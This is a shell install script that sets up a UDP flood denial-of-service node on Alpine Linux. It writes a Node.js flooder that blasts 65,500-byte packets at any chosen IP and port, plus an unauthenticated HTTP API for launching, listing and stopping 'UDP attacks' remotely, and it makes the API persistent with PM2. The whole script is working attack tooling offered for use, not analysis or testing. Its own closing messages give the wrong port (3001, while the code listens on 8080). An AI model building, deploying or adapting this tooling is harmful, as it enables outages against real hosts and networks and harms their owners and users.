#!/bin/sh

log() {
    echo "[$(date '+%Y-%m-%d %H:%M:%S')] $1"
}

error() {
    echo "[ERROR] [$(date '+%Y-%m-%d %H:%M:%S')] $1"
}

if [ "$(id -u)" -ne 0 ]; then
   error "Script must be run as root"
   exit 1
fi

log "Starting server installation for Alpine Linux"

log "Updating package repository"
apk update
apk upgrade

log "Installing dependencies"
apk add curl wget git build-base python3

log "Installing Node.js"
apk add nodejs npm

log "Node.js version: $(node -v)"
log "NPM version: $(npm -v)"

log "Installing PM2 globally"
npm install -g pm2

PROJECT_DIR="/opt/udp-server"
mkdir -p $PROJECT_DIR
cd $PROJECT_DIR

log "Creating udp.js"
cat > udp.js << 'UDPEOF'
const dgram = require('dgram');
const fs = require('fs');

const target = process.argv[2];
const port = process.argv[3];
const duration = process.argv[4];
const processId = process.argv[5] || 'unknown';
const BANDWIDTH_LOG = '/var/log/udp-bandwidth.log';

let totalBytesSent = 0;
let packetsSent = 0;
let startTime = Date.now();

function generatePayload(size) {
    let payload = Buffer.alloc(size);
    payload.fill('PermenMD');
    return payload;
}

const payload = generatePayload(65500);

function logBandwidth() {
    const elapsedSeconds = (Date.now() - startTime) / 1000;
    const bytesPerSecond = totalBytesSent / elapsedSeconds;
    const bitsPerSecond = bytesPerSecond * 8;
    const mbps = bitsPerSecond / (1024 * 1024);
    const mbytesTotal = totalBytesSent / (1024 * 1024);
    const gbytesTotal = totalBytesSent / (1024 * 1024 * 1024);
    
    let transferStr;
    if (gbytesTotal >= 1) {
        transferStr = gbytesTotal.toFixed(2) + ' GBytes';
    } else {
        transferStr = mbytesTotal.toFixed(2) + ' MBytes';
    }
    
    let bitrateStr;
    if (mbps >= 1000) {
        bitrateStr = (mbps / 1000).toFixed(2) + ' Gbits/sec';
    } else {
        bitrateStr = mbps.toFixed(2) + ' Mbits/sec';
    }
    
    const logLine = processId + ' ' + target + ' port ' + port + ' ' + packetsSent + ' packets ' + transferStr + ' ' + bitrateStr;
    console.log(logLine);
    fs.appendFileSync(BANDWIDTH_LOG, logLine + '\n');
}

console.log('Connecting to host ' + target + ', port ' + port);
console.log('UDP attack started ' + target + ' port ' + port + ' duration ' + duration + 's');

const bandwidthInterval = setInterval(logBandwidth, 1000);

const attackInterval = setInterval(() => {
    const socket = dgram.createSocket('udp4');
    for (let p = 0; p < 50; p++) {
        socket.send(payload, 0, payload.length, port, target);
        totalBytesSent += payload.length;
        packetsSent++;
        socket.send(payload, 0, payload.length, port, target);
        totalBytesSent += payload.length;
        packetsSent++;
        socket.send(payload, 0, payload.length, port, target);
        totalBytesSent += payload.length;
        packetsSent++;
        socket.send(payload, 0, payload.length, port, target);
        totalBytesSent += payload.length;
        packetsSent++;
        socket.send(payload, 0, payload.length, port, target);
        totalBytesSent += payload.length;
        packetsSent++;
        socket.send(payload, 0, payload.length, port, target);
        totalBytesSent += payload.length;
        packetsSent++;
        socket.send(payload, 0, payload.length, port, target);
        totalBytesSent += payload.length;
        packetsSent++;
        socket.send(payload, 0, payload.length, port, target);
        totalBytesSent += payload.length;
        packetsSent++;
        socket.send(payload, 0, payload.length, port, target);
        totalBytesSent += payload.length;
        packetsSent++;
        socket.send(payload, 0, payload.length, port, target);
        totalBytesSent += payload.length;
        packetsSent++;
        socket.send(payload, 0, payload.length, port, target);
        totalBytesSent += payload.length;
        packetsSent++;
        socket.send(payload, 0, payload.length, port, target);
        totalBytesSent += payload.length;
        packetsSent++;
        socket.send(payload, 0, payload.length, port, target);
        totalBytesSent += payload.length;
        packetsSent++;
        socket.send(payload, 0, payload.length, port, target);
        totalBytesSent += payload.length;
        packetsSent++;
        socket.send(payload, 0, payload.length, port, target);
        totalBytesSent += payload.length;
        packetsSent++;
        socket.send(payload, 0, payload.length, port, target);
        totalBytesSent += payload.length;
        packetsSent++;
        socket.send(payload, 0, payload.length, port, target);
        totalBytesSent += payload.length;
        packetsSent++;
        socket.send(payload, 0, payload.length, port, target);
        totalBytesSent += payload.length;
        packetsSent++;
        socket.send(payload, 0, payload.length, port, target);
        totalBytesSent += payload.length;
        packetsSent++;
        socket.send(payload, 0, payload.length, port, target);
        totalBytesSent += payload.length;
        packetsSent++;
        socket.send(payload, 0, payload.length, port, target);
        totalBytesSent += payload.length;
        packetsSent++;
        socket.send(payload, 0, payload.length, port, target);
        totalBytesSent += payload.length;
        packetsSent++;
    }
    socket.send(payload, 0, payload.length, port, target, (err) => {
        if (err) {
            console.error('Error sending packet: ' + err.message);
        }
        socket.close();
    });
}, 1);

setTimeout(() => {
    clearInterval(attackInterval);
    clearInterval(bandwidthInterval);
    
    const totalTime = (Date.now() - startTime) / 1000;
    const avgBytesPerSecond = totalBytesSent / totalTime;
    const avgBitsPerSecond = avgBytesPerSecond * 8;
    const avgMbps = avgBitsPerSecond / (1024 * 1024);
    const totalMB = totalBytesSent / (1024 * 1024);
    const totalGB = totalBytesSent / (1024 * 1024 * 1024);
    
    let transferStr;
    if (totalGB >= 1) {
        transferStr = totalGB.toFixed(2) + ' GBytes';
    } else {
        transferStr = totalMB.toFixed(2) + ' MBytes';
    }
    
    let bitrateStr;
    if (avgMbps >= 1000) {
        bitrateStr = (avgMbps / 1000).toFixed(2) + ' Gbits/sec';
    } else {
        bitrateStr = avgMbps.toFixed(2) + ' Mbits/sec';
    }
    
    console.log('- - - - - - - - - - - - - - - - - - - - - - - - -');
    console.log(processId + ' ' + target + ' port ' + port);
    console.log('0.00-' + totalTime.toFixed(2) + ' sec ' + transferStr + ' ' + bitrateStr + ' sender');
    
    const finalLog = 'SUMMARY ' + processId + ' ' + target + ' port ' + port + ' 0.00-' + totalTime.toFixed(2) + ' sec ' + transferStr + ' ' + bitrateStr + ' sender';
    fs.appendFileSync(BANDWIDTH_LOG, finalLog + '\n');
    
    console.log('UDP attack completed ' + target + ' port ' + port);
    process.exit(0);
}, duration * 1000);
UDPEOF

log "Creating api.js"
cat > api.js << 'APIEOF'
const express = require('express');
const { exec } = require('child_process');
const fs = require('fs');

const app = express();
const PORT = 8080;
const LOG_FILE = '/var/log/udp-api.log';

function writeLog(message) {
    const timestamp = new Date().toISOString();
    const logLine = '[' + timestamp + '] ' + message;
    console.log(logLine);
    fs.appendFileSync(LOG_FILE, logLine + '\n');
}

app.use((req, res, next) => {
    writeLog(req.method + ' ' + req.url + ' IP:' + req.ip);
    next();
});

app.get('/status', (req, res) => {
    exec('pm2 jlist', (error, stdout, stderr) => {
        if (error) {
            return res.json({ status: 'error', active: false });
        }
        
        try {
            const processes = JSON.parse(stdout);
            const attackProcesses = processes.filter(p => p.name && p.name.startsWith('udp-attack-'));
            const activeAttacks = attackProcesses.filter(p => p.pm2_env.status === 'online');
            
            res.json({
                status: activeAttacks.length > 0 ? 'active' : 'inactive',
                active_attacks: activeAttacks.length,
                total_attacks: attackProcesses.length,
                timestamp: new Date().toISOString()
            });
        } catch (e) {
            res.json({ status: 'error', active: false });
        }
    });
});

app.get('/api/a', (req, res) => {
    const target = req.query.t;
    const port = req.query.p;
    const duration = req.query.d;
    
    if (!target || !port || !duration) {
        return res.status(400).json({ error: 'Missing parameters' });
    }
    
    const ipRegex = /^(\d{1,3}\.){3}\d{1,3}$/;
    if (!ipRegex.test(target)) {
        return res.status(400).json({ error: 'Invalid target IP' });
    }
    
    if (port < 1 || port > 65535) {
        return res.status(400).json({ error: 'Invalid port' });
    }
    
    if (duration < 1 || duration > 3600) {
        return res.status(400).json({ error: 'Invalid duration' });
    }
    
    const processName = 'udp-attack-' + Date.now();
    const cmd = 'pm2 start udp.js --name ' + processName + ' -- ' + target + ' ' + port + ' ' + duration + ' ' + processName;
    
    exec(cmd, (error, stdout, stderr) => {
        if (error) {
            writeLog('ERROR Failed to start attack: ' + error.message);
            return res.status(500).json({ error: 'Failed to start attack' });
        }
        
        writeLog('ATTACK STARTED Target:' + target + ':' + port + ' Duration:' + duration + 's Process:' + processName);
        
        res.json({
            success: true,
            target: target,
            port: parseInt(port),
            duration: parseInt(duration),
            process: processName,
            timestamp: new Date().toISOString()
        });
    });
});

app.get('/api/stop', (req, res) => {
    exec('pm2 delete all', (error, stdout, stderr) => {
        writeLog('STOP All attacks stopped');
        res.json({ success: true, message: 'All attacks stopped' });
    });
});

app.listen(PORT, '0.0.0.0', () => {
    writeLog('API Server started on port ' + PORT);
});
APIEOF

log "Initializing npm project"
npm init -y

log "Installing express"
npm install express

log "Setting up log files"
mkdir -p /var/log
touch /var/log/udp-api.log
touch /var/log/udp-bandwidth.log
chmod 644 /var/log/udp-api.log
chmod 644 /var/log/udp-bandwidth.log

log "Starting API server with PM2"
pm2 start api.js --name udp-api
pm2 save

log "Configuring PM2 startup for Alpine Linux (OpenRC)"
pm2 startup alpine

log "SERVER INSTALLATION COMPLETE"
log "API Server running on port 3001"
log "Endpoints:"
log "  GET /status"
log "  GET /api/a?t=IP&p=PORT&d=DURATION"
log "  GET /api/stop"
log ""
log "Example:"
log "  http://SERVER_IP:3001/api/a?t=192.168.1.100&p=80&d=60"
log ""
log "PM2 Commands:"
log "  pm2 list"
log "  pm2 logs"
log "  pm2 restart all"
log "  pm2 stop all"
